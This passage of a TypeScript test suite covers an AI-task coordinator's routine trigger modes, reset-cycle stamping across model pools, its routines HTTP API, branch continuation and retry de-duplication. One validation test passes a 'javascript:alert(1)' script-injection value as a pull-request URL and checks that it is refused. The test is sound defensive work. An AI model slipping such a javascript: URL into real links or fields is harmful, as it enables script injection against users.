      allowOverage: false,
      poolGroupPolicies: {
        gemini: { alertsEnabled: true, dispatchEnabled: true },
        claude: { alertsEnabled: true, dispatchEnabled: true },
      },
      autonomy: { quenched: false, remainingMs: 0 },
      runnersOnline: 1,
      activeRuns: [],
      catalog: CANONICAL_AGY_MODELS,
      backlog: {
        pendingItems: [],
        activeRepositoryIds: [],
        activeCount: 0,
        concurrency: 'single',
        minHeadroomPercent: 10,
      },
      routines: [
        {
          enabled: true,
          eligibility: { state: 'ready', label: 'Ready', detail: 'Dispatches on Claude' },
        },
      ],
    });
    assert.equal(forecast.state, 'armed');
    assert.notEqual(forecast.headline, 'Holding · No dispatchable pool');
    assert.match(forecast.headline, /Routine ready/);
  });

  it('treats equivalent ISO reset timestamps with and without milliseconds as the same cycle', async () => {
    return withTempDir('routine_cycle_iso_norm_', async (dir) => {
      const { db, coordinator } = makeCoordinator(dir, {
        defaultDispatchModel: 'claude-sonnet-5-5',
      });
      try {
        const legacyStamp = '2026-12-27T00:47:03Z';
        const normalizedStamp = '2026-12-27T00:47:03.000Z';
        const rt = coordinator.queue.createRoutineTask({
          title: 'Open Claude pool',
          prompt: 'ping',
          repositoryId: 'agylity',
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'low' }],
          triggerMode: 'on_reset',
        });
        coordinator.queue.updateRoutineTask(rt.id, {
          lastTriggeredResetTime: legacyStamp,
          lastTriggeredCycles: { claude: legacyStamp },
        });
        const spawned = await coordinator.triggerEligibleAutonomousTasks([
          openPool('claude', normalizedStamp),
        ]);
        assert.equal(spawned.length, 0);
      } finally {
        db.close();
      }
    });
  });
});

describe('Routine trigger mode HTTP contract and seeding', () => {
  it('defaults to pre_reset, validates triggerMode, and seeds on_reset creation and mode switches', async () => {
    return withTempDir('routine_mode_http_', async (dir) => {
      const { db, configStore, coordinator } = makeCoordinator(dir, {
        defaultDispatchModel: 'claude-sonnet-5-5',
      });
      const resetTime = new Date(Date.now() + 4 * 24 * 3_600_000).toISOString();
      await coordinator.triggerEligibleAutonomousTasks([openPool('claude', resetTime)]);
      const { server, port } = await startWebServer({
        configStore,
        coordinator,
        host: '127.0.0.1',
        port: 0,
      });
      try {
        const base = `http://127.0.0.1:${port}`;
        const baseRoutine = {
          title: 'Mode routine',
          prompt: 'Do the routine',
          repositoryId: 'agylity',
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'medium' }],
        };

        const invalid = await ky.post(`${base}/api/routines`, {
          json: { ...baseRoutine, triggerMode: 'whenever' },
          throwHttpErrors: false,
        });
        assert.equal(invalid.status, 400);

        const defaulted = await ky
          .post(`${base}/api/routines`, { json: baseRoutine })
          .json<{ id: string; triggerMode: string }>();
        assert.equal(defaulted.triggerMode, 'pre_reset');

        const onReset = await ky
          .post(`${base}/api/routines`, {
            json: { ...baseRoutine, title: 'On reset routine', triggerMode: 'on_reset' },
          })
          .json<{ id: string; triggerMode: string; lastTriggeredCycles: Record<string, string> }>();
        assert.equal(onReset.triggerMode, 'on_reset');
        assert.equal(onReset.lastTriggeredCycles.claude, resetTime);

        const patched = await ky
          .patch(`${base}/api/routines/${encodeURIComponent(defaulted.id)}`, {
            json: { triggerMode: 'on_reset' },
          })
          .json<{ triggerMode: string; lastTriggeredCycles: Record<string, string> }>();
        assert.equal(patched.triggerMode, 'on_reset');
        assert.equal(patched.lastTriggeredCycles.claude, resetTime);

        const back = await ky
          .patch(`${base}/api/routines/${encodeURIComponent(defaulted.id)}`, {
            json: { triggerMode: 'pre_reset' },
          })
          .json<{ triggerMode: string; lastTriggeredCycles: Record<string, string> }>();
        assert.equal(back.triggerMode, 'pre_reset');
        assert.deepEqual(back.lastTriggeredCycles, {});
      } finally {
        await closeWebServer(server);

        db.close();
      }
    });
  });

  it('preserves existing on_reset stamps and seeds a newly added active pool on cascade patch', async () => {
    return withTempDir('routine_cascade_seed_', async (dir) => {
      const { db, configStore, coordinator } = makeCoordinator(dir);
      const geminiReset = new Date(Date.now() + 5 * 24 * 3_600_000).toISOString();
      await coordinator.triggerEligibleAutonomousTasks([
        unopenedPool('claude'),
        openPool('gemini', geminiReset),
      ]);
      const { server, port } = await startWebServer({
        configStore,
        coordinator,
        host: '127.0.0.1',
        port: 0,
      });
      try {
        const base = `http://127.0.0.1:${port}`;
        const created = await ky
          .post(`${base}/api/routines`, {
            json: {
              title: 'Cascade seed',
              prompt: 'Run once per cycle',
              repositoryId: 'agylity',
              cascade: [{ model: 'claude-sonnet-5-5', effort: 'medium' }],
              triggerMode: 'on_reset',
            },
          })
          .json<{ id: string; lastTriggeredCycles: Record<string, string> }>();
        assert.equal(created.lastTriggeredCycles.claude, undefined);

        const spawned = await coordinator.triggerEligibleRoutines([
          unopenedPool('claude'),
          openPool('gemini', geminiReset),
        ]);
        assert.equal(spawned.length, 1);
        assert.equal(spawned[0]!.poolGroup, 'claude');
        assert.equal(
          coordinator.queue.getRoutineTask(created.id)!.lastTriggeredCycles.claude,
          'unopened'
        );

        const patched = await ky
          .patch(`${base}/api/routines/${encodeURIComponent(created.id)}`, {
            json: {
              cascade: [
                { model: 'claude-sonnet-5-5', effort: 'medium' },
                { model: 'gemini-4-hydrogen', effort: 'medium' },
              ],
            },
          })
          .json<{ lastTriggeredCycles: Record<string, string>; lastTriggeredResetTime: string }>();
        assert.equal(patched.lastTriggeredCycles.claude, 'unopened');
        assert.equal(patched.lastTriggeredCycles.gemini, geminiReset);
        assert.equal(patched.lastTriggeredResetTime, 'unopened');

        await coordinator.reportTaskStatus(spawned[0]!.id, { status: 'completed' });
        await ky.patch(`${base}/api/routines/${encodeURIComponent(created.id)}`, {
          json: { cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }] },
        });
        const eligibility = coordinator.computeRoutineEligibility(
          coordinator.queue.getRoutineTask(created.id)!,
          [unopenedPool('claude'), openPool('gemini', geminiReset)]
        );
        assert.equal(eligibility.state, 'cycle_complete');
        assert.equal(
          eligibility.detail,
          `Waiting for the next weekly reset on Gemini Models (current cycle ends ${geminiReset}).`
        );
      } finally {
        await closeWebServer(server);

        db.close();
      }
    });
  });

  it('leaves a newly added unopened pool unstamped when patching an on_reset cascade', async () => {
    return withTempDir('routine_cascade_unopened_', async (dir) => {
      const { db, configStore, coordinator } = makeCoordinator(dir);
      const claudeReset = new Date(Date.now() + 3 * 24 * 3_600_000).toISOString();
      await coordinator.triggerEligibleAutonomousTasks([
        openPool('claude', claudeReset),
        unopenedPool('gemini'),
      ]);
      const { server, port } = await startWebServer({
        configStore,
        coordinator,
        host: '127.0.0.1',
        port: 0,
      });
      try {
        const base = `http://127.0.0.1:${port}`;
        const created = await ky
          .post(`${base}/api/routines`, {
            json: {
              title: 'Cascade unopened',
              prompt: 'Run once per cycle',
              repositoryId: 'agylity',
              cascade: [{ model: 'claude-sonnet-5-5', effort: 'medium' }],
              triggerMode: 'on_reset',
            },
          })
          .json<{ id: string; lastTriggeredCycles: Record<string, string> }>();
        assert.equal(created.lastTriggeredCycles.claude, claudeReset);

        const patched = await ky
          .patch(`${base}/api/routines/${encodeURIComponent(created.id)}`, {
            json: {
              cascade: [
                { model: 'claude-sonnet-5-5', effort: 'medium' },
                { model: 'gemini-4-hydrogen', effort: 'medium' },
              ],
            },
          })
          .json<{ lastTriggeredCycles: Record<string, string> }>();
        assert.equal(patched.lastTriggeredCycles.claude, claudeReset);
        assert.equal(patched.lastTriggeredCycles.gemini, undefined);
      } finally {
        await closeWebServer(server);

        db.close();
      }
    });
  });

  it('persists and forwards continueBranch and existingPrUrl on dispatch and dispatchContinuation', async () => {
    return withCoordinator(
      'continue_branch_',
      {
        coordinatorEnabled: true,
        minDispatchHeadroomPercent: 0,
        repositories: [
          { id: 'agylity', name: 'agylity', path: '/repos/agylity', defaultBranch: 'main' },
        ],
      },
      async ({ coordinator }) => {
        const pool = openPool('gemini', new Date(Date.now() + 86_400_000).toISOString());
        await coordinator.triggerEligibleAutonomousTasks([pool]);

        const refusedMain = await coordinator.dispatch({
          repositoryId: 'agylity',
          prompt: 'Try to push to main',
          continueBranch: 'main',
          allowOverage: true,
        });
        assert.equal(refusedMain.success, false);

        const refusedUrl = await coordinator.dispatch({
          repositoryId: 'agylity',
          prompt: 'Bad existingPrUrl',
          continueBranch: 'agy/12345678-feature',
          existingPrUrl: 'javascript:alert(1)',
          allowOverage: true,
        });
        assert.equal(refusedUrl.success, false);

        const parent = await coordinator.dispatch({
          repositoryId: 'agylity',
          title: 'Initial feature',
          prompt: 'Implement initial feature',
          allowOverage: true,
        });
        assert.equal(parent.success, true);
        assert.ok(parent.taskId && parent.branchName);

        coordinator.queue.claimNext({ runnerId: 'r-1' });
        await coordinator.reportTaskStatus(parent.taskId, {
          status: 'completed',
          runnerId: 'r-1',
          branchName: parent.branchName,
          prUrl: 'https://github.com/org/agylity/pull/17',
        });

        const followUp = await coordinator.dispatchContinuation({
          taskId: parent.taskId,
          branchName: parent.branchName,
          prompt: 'Address PR review comments',
        });
        assert.equal(followUp.success, true);
        assert.equal(followUp.branchName, parent.branchName);
        assert.ok(followUp.taskId);

        const stored = coordinator.queue.getTask(followUp.taskId);
        assert.equal(stored?.continueBranch, parent.branchName);
        assert.equal(stored?.existingPrUrl, 'https://github.com/org/agylity/pull/17');

        coordinator.queue.claimNext({ runnerId: 'r-2' });
        await coordinator.reportTaskStatus(followUp.taskId, {
          status: 'failed',
          runnerId: 'r-2',
          error: 'transient failure',
        });

        const failedFollowUp = coordinator.queue.getTask(followUp.taskId);
        assert.equal(failedFollowUp?.status, 'failed');

        const retried = await coordinator.retryTask(failedFollowUp);
        assert.equal(retried.success, true);
        assert.equal(retried.branchName, parent.branchName);
        assert.ok(retried.taskId);

        const retriedTask = coordinator.queue.getTask(retried.taskId);
        assert.equal(retriedTask?.continueBranch, parent.branchName);
        assert.equal(retriedTask?.existingPrUrl, 'https://github.com/org/agylity/pull/17');
      }
    );
  });

  it('enforces terminal status and instance-scoped retryInFlight in Coordinator.retryTask', async () => {
    await withTempDir('coord_retry_dedup_', async (dir) => {
      const storeA = new ConfigStore(path.join(dir, 'a.db'), { coordinatorEnabled: true });
      const storeB = new ConfigStore(path.join(dir, 'b.db'), { coordinatorEnabled: true });
      const coordA = new Coordinator({ configStore: storeA });
      const coordB = new Coordinator({ configStore: storeB });

      try {
        const queued = coordA.queue.enqueue({
          repositoryId: 'agylity',
          repositoryName: 'agylity',
          repositoryPath: '/repos/agylity',
          prompt: 'Not terminal yet',
          cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
        });
        const nonTerminal = await coordA.retryTask(queued);
        assert.equal(nonTerminal.success, false);
        assert.equal(nonTerminal.code, 'task_not_terminal');
        assert.equal(nonTerminal.status, 'queued');

        const finishedA = coordA.queue.enqueue({
          repositoryId: 'agylity',
          repositoryName: 'agylity',
          repositoryPath: '/repos/agylity',
          prompt: 'Retry me',
          cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
        });
        coordA.queue.updateTaskStatus(finishedA.id, { status: 'failed', error: 'err' });
        const taskA = coordA.queue.getTask(finishedA.id)!;

        let releaseA!: () => void;
        let callsA = 0;
        coordA.dispatch = async () => {
          callsA += 1;
          await new Promise<void>((resolve) => {
            releaseA = resolve;
          });
          return { success: true, repo: 'agylity', taskId: 'retried-a', status: 'queued' };
        };

        let callsB = 0;
        coordB.dispatch = async () => {
          callsB += 1;
          return { success: true, repo: 'agylity', taskId: 'retried-b', status: 'queued' };
        };

        const firstA = coordA.retryTask(taskA);
        const dupA = await coordA.retryTask(taskA);
        assert.equal(dupA.success, false);
        assert.equal(dupA.code, 'retry_in_progress');
        assert.equal(dupA.status, 'failed');
        assert.equal(callsA, 1);

        // Separate Coordinator instance must have an isolated retryInFlight set
        const onB = await coordB.retryTask(taskA);
        assert.equal(onB.success, true);
        assert.equal(callsB, 1);

        releaseA();
        const doneA = await firstA;
        assert.equal(doneA.success, true);
      } finally {
        storeA.close();
        storeB.close();
      }
    });
  });
});
